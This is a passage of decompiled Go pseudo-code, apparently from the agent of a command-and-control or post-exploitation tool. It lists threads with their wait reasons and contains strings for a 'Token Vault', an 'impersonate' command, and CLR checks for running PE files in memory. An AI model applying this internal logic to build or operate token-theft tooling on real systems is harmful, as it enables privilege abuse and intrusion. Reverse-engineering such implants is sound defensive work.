                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitUserreques;
                    v2817 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2818 = runtime.concatstring2(0, v2126, v1847, v2817._0, v2817._1);
                    v1126 = v2818._0;
                    v1125 = v2818._1;
                    goto LABEL_1293;
                  case '7':
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1136 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1136;
                    v1137 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1137;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrexecutiv;
                    v2815 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2816 = runtime.concatstring2(0, v2126, v1847, v2815._0, v2815._1);
                    v1126 = v2816._0;
                    v1125 = v2816._1;
                    goto LABEL_1293;
                  case '8':
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1134 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1134;
                    v1135 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1135;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrfreepage;
                    v2813 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2814 = runtime.concatstring2(0, v2126, v1847, v2813._0, v2813._1);
                    v1126 = v2814._0;
                    v1125 = v2814._1;
                    goto LABEL_1293;
                  case '9':
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1132 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1132;
                    v1133 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1133;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrpagein;
                    v2811 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2812 = runtime.concatstring2(0, v2126, v1847, v2811._0, v2811._1);
                    v1126 = v2812._0;
                    v1125 = v2812._1;
                    goto LABEL_1293;
                  default:
                    break;
                }
              }
              if ( v1131 == 2 )
              {
                switch ( *(_WORD *)a8 )
                {
                  case 0x3031:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1216 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1216;
                    v1217 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1217;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrpoolallo;
                    v2895 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2896 = runtime.concatstring2(0, v2126, v1847, v2895._0, v2895._1);
                    v1126 = v2896._0;
                    v1125 = v2896._1;
                    break;
                  case 0x3131:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1214 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1214;
                    v1215 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1215;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrdelayexe;
                    v2893 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2894 = runtime.concatstring2(0, v2126, v1847, v2893._0, v2893._1);
                    v1126 = v2894._0;
                    v1125 = v2894._1;
                    break;
                  case 0x3231:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1212 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1212;
                    v1213 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1213;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrsuspende;
                    v2891 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2892 = runtime.concatstring2(0, v2126, v1847, v2891._0, v2891._1);
                    v1126 = v2892._0;
                    v1125 = v2892._1;
                    break;
                  case 0x3331:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1210 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1210;
                    v1211 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1211;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWruserrequ;
                    v2889 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2890 = runtime.concatstring2(0, v2126, v1847, v2889._0, v2889._1);
                    v1126 = v2890._0;
                    v1125 = v2890._1;
                    break;
                  case 0x3431:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1208 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1208;
                    v1209 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1209;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWreventpai;
                    v2887 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2888 = runtime.concatstring2(0, v2126, v1847, v2887._0, v2887._1);
                    v1126 = v2888._0;
                    v1125 = v2888._1;
                    break;
                  case 0x3531:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1206 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1206;
                    v1207 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1207;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrqueue;
                    v2885 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2886 = runtime.concatstring2(0, v2126, v1847, v2885._0, v2885._1);
                    v1126 = v2886._0;
                    v1125 = v2886._1;
                    break;
                  case 0x3631:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1204 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1204;
                    v1205 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1205;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrlpcrecei;
                    v2883 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2884 = runtime.concatstring2(0, v2126, v1847, v2883._0, v2883._1);
                    v1126 = v2884._0;
                    v1125 = v2884._1;
                    break;
                  case 0x3731:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1202 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1202;
                    v1203 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1203;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrlpcreply;
                    v2881 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2882 = runtime.concatstring2(0, v2126, v1847, v2881._0, v2881._1);
                    v1126 = v2882._0;
                    v1125 = v2882._1;
                    break;
                  case 0x3831:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1200 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1200;
                    v1201 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1201;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrvirtualm;
                    v2879 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2880 = runtime.concatstring2(0, v2126, v1847, v2879._0, v2879._1);
                    v1126 = v2880._0;
                    v1125 = v2880._1;
                    break;
                  case 0x3931:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1198 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1198;
                    v1199 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1199;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrpageout;
                    v2877 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2878 = runtime.concatstring2(0, v2126, v1847, v2877._0, v2877._1);
                    v1126 = v2878._0;
                    v1125 = v2878._1;
                    break;
                  case 0x3032:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1196 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1196;
                    v1197 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1197;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrrendezvo;
                    v2875 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2876 = runtime.concatstring2(0, v2126, v1847, v2875._0, v2875._1);
                    v1126 = v2876._0;
                    v1125 = v2876._1;
                    break;
                  case 0x3132:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1194 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1194;
                    v1195 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1195;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrkeyedeve;
                    v2873 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2874 = runtime.concatstring2(0, v2126, v1847, v2873._0, v2873._1);
                    v1126 = v2874._0;
                    v1125 = v2874._1;
                    break;
                  case 0x3232:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1192 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1192;
                    v1193 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1193;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrterminat;
                    v2871 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2872 = runtime.concatstring2(0, v2126, v1847, v2871._0, v2871._1);
                    v1126 = v2872._0;
                    v1125 = v2872._1;
                    break;
                  case 0x3332:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1190 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1190;
                    v1191 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1191;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrprocessi;
                    v2869 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2870 = runtime.concatstring2(0, v2126, v1847, v2869._0, v2869._1);
                    v1126 = v2870._0;
                    v1125 = v2870._1;
                    break;
                  case 0x3432:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1188 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1188;
                    v1189 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1189;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrcpuratec;
                    v2867 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2868 = runtime.concatstring2(0, v2126, v1847, v2867._0, v2867._1);
                    v1126 = v2868._0;
                    v1125 = v2868._1;
                    break;
                  case 0x3532:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1186 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1186;
                    v1187 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1187;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrcallouts;
                    v2865 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2866 = runtime.concatstring2(0, v2126, v1847, v2865._0, v2865._1);
                    v1126 = v2866._0;
                    v1125 = v2866._1;
                    break;
                  case 0x3632:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1184 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1184;
                    v1185 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1185;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrkernel;
                    v2863 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2864 = runtime.concatstring2(0, v2126, v1847, v2863._0, v2863._1);
                    v1126 = v2864._0;
                    v1125 = v2864._1;
                    break;
                  case 0x3732:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1182 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1182;
                    v1183 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1183;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrresource;
                    v2861 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2862 = runtime.concatstring2(0, v2126, v1847, v2861._0, v2861._1);
                    v1126 = v2862._0;
                    v1125 = v2862._1;
                    break;
                  case 0x3832:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1180 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1180;
                    v1181 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1181;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrpushlock;
                    v2859 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2860 = runtime.concatstring2(0, v2126, v1847, v2859._0, v2859._1);
                    v1126 = v2860._0;
                    v1125 = v2860._1;
                    break;
                  case 0x3932:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1178 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1178;
                    v1179 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1179;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrmutex;
                    v2857 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2858 = runtime.concatstring2(0, v2126, v1847, v2857._0, v2857._1);
                    v1126 = v2858._0;
                    v1125 = v2858._1;
                    break;
                  case 0x3033:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1176 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1176;
                    v1177 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1177;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrquantume;
                    v2855 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2856 = runtime.concatstring2(0, v2126, v1847, v2855._0, v2855._1);
                    v1126 = v2856._0;
                    v1125 = v2856._1;
                    break;
                  case 0x3133:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1174 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1174;
                    v1175 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1175;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrdispatch;
                    v2853 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2854 = runtime.concatstring2(0, v2126, v1847, v2853._0, v2853._1);
                    v1126 = v2854._0;
                    v1125 = v2854._1;
                    break;
                  case 0x3233:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1172 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1172;
                    v1173 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1173;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrpreempte;
                    v2851 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2852 = runtime.concatstring2(0, v2126, v1847, v2851._0, v2851._1);
                    v1126 = v2852._0;
                    v1125 = v2852._1;
                    break;
                  case 0x3333:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1170 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1170;
                    v1171 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1171;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWryieldexe;
                    v2849 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2850 = runtime.concatstring2(0, v2126, v1847, v2849._0, v2849._1);
                    v1126 = v2850._0;
                    v1125 = v2850._1;
                    break;
                  case 0x3433:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1168 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1168;
                    v1169 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1169;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrfastmute;
                    v2847 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2848 = runtime.concatstring2(0, v2126, v1847, v2847._0, v2847._1);
                    v1126 = v2848._0;
                    v1125 = v2848._1;
                    break;
                  case 0x3533:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1166 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1166;
                    v1167 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1167;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrguardedm;
                    v2845 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2846 = runtime.concatstring2(0, v2126, v1847, v2845._0, v2845._1);
                    v1126 = v2846._0;
                    v1125 = v2846._1;
                    break;
                  case 0x3633:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1164 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1164;
                    v1165 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1165;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrrundown;
                    v2843 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2844 = runtime.concatstring2(0, v2126, v1847, v2843._0, v2843._1);
                    v1126 = v2844._0;
                    v1125 = v2844._1;
                    break;
                  case 0x3733:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1162 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1162;
                    v1163 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1163;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWralertbyt;
                    v2841 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2842 = runtime.concatstring2(0, v2126, v1847, v2841._0, v2841._1);
                    v1126 = v2842._0;
                    v1125 = v2842._1;
                    break;
                  case 0x3833:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1160 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1160;
                    v1161 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1161;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrdeferred;
                    v2839 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2840 = runtime.concatstring2(0, v2126, v1847, v2839._0, v2839._1);
                    v1126 = v2840._0;
                    v1125 = v2840._1;
                    break;
                  case 0x3933:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1158 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1158;
                    v1159 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1159;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrphysical;
                    v2837 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2838 = runtime.concatstring2(0, v2126, v1847, v2837._0, v2837._1);
                    v1126 = v2838._0;
                    v1125 = v2838._1;
                    break;
                  case 0x3034:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1156 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1156;
                    v1157 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1157;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrioring;
                    v2835 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2836 = runtime.concatstring2(0, v2126, v1847, v2835._0, v2835._1);
                    v1126 = v2836._0;
                    v1125 = v2836._1;
                    break;
                  case 0x3134:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1154 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1154;
                    v1155 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1155;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitWrmdlcache;
                    v2833 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2834 = runtime.concatstring2(0, v2126, v1847, v2833._0, v2833._1);
                    v1126 = v2834._0;
                    v1125 = v2834._1;
                    break;
                  case 0x3234:
                    v2359 = 0;
                    v2360 = 0;
                    v2361 = 0;
                    v1152 = runtime.convTstring(v2319, v2065);
                    *(_QWORD *)&v2359 = &RTYPE_string;
                    *((_QWORD *)&v2359 + 1) = v1152;
                    v1153 = runtime.convTstring(v2317, v2064);
                    *(_QWORD *)&v2360 = &RTYPE_string;
                    *((_QWORD *)&v2360 + 1) = v1153;
                    *(_QWORD *)&v2361 = &RTYPE_string;
                    *((_QWORD *)&v2361 + 1) = &sWaitMaximumwai;
                    v2831 = fmt.Sprintf("%-10s|%-20s|%s\n", 15, &v2359, 3, 3);
                    v2832 = runtime.concatstring2(0, v2126, v1847, v2831._0, v2831._1);
                    v1126 = v2832._0;
                    v1125 = v2832._1;
                    break;
                  default:
                    v1125 = v1847;
                    v1126 = v2126;
                    break;
                }
              }
              else
              {
                v1125 = v1847;
                v1126 = v2126;
              }
            }
          }
          else
          {
            v1125 = v1847;
            v1126 = v2126;
          }
LABEL_1293:
          v1124 = v1943 + 1;
          v1122 = v2320;
          v1123 = v2066;
          a4 = v1125;
          a6 = v1126;
          v1770 = v2118;
          v1771 = v1839;
        }
      case 59265LL:
        if ( a7 > 1 )
        {
          v2354 = runtime.concatstring3(
                    0,
                    "[*] Added to Token Vault: '",
                    27,
                    a6,
                    a7,
                    "'\n[+] Use the 'impersonate' command to impersonate this user's token",
                    68);
          runtime.deferreturn(v2354._0, v2354._1, v1036, v1037, v1038, v1039, v1040, v1041, v1042);
          result._1 = v2354._1;
          result._0 = v2354._0;
          return result;
        }
        goto LABEL_1046;
      default:
        goto LABEL_1032;
    }
  }
  if ( ii > 16341 )
  {
    if ( ii <= 22708 )
    {
      if ( ii <= 18123 )
      {
        if ( ii > 16797 )
        {
          switch ( ii )
          {
            case 17536LL:
              if ( a7 <= 1 )
                goto LABEL_1046;
              v3394 = strings.Split(a6, a7, unk_90EFF0, 1);
              LODWORD(a2) = v3394._1;
              if ( (__int64)v3394._1 < 2 || *(_QWORD *)(v3394._0 + 8LL) != 2 )
                goto LABEL_1046;
              if ( **(_WORD **)v3394._0 != 12593 )
              {
                if ( **(_WORD **)v3394._0 == 12849 )
                {
                  ii = *(_QWORD *)(v3394._0 + 24LL);
                  if ( ii == 1 )
                  {
                    v191 = *(_BYTE **)(v3394._0 + 16LL);
                    if ( *v191 == 48 )
                    {
                      v2354._0 = "[-] This host does not contain CLR v4 or v2";
                      v2354._1 = 43;
                      runtime.deferreturn(
                        (unsigned int)"[-] This host does not contain CLR v4 or v2",
                        v3394._1,
                        1,
                        a4,
                        (_DWORD)k,
                        a6,
                        a7,
                        (_DWORD)a8,
                        a9);
                      result._1 = v2354._1;
                      result._0 = v2354._0;
                      return result;
                    }
                    if ( *v191 == 49 )
                    {
                      v2354._0 = "[-] This host does not contain CLR required by your PE";
                      v2354._1 = 54;
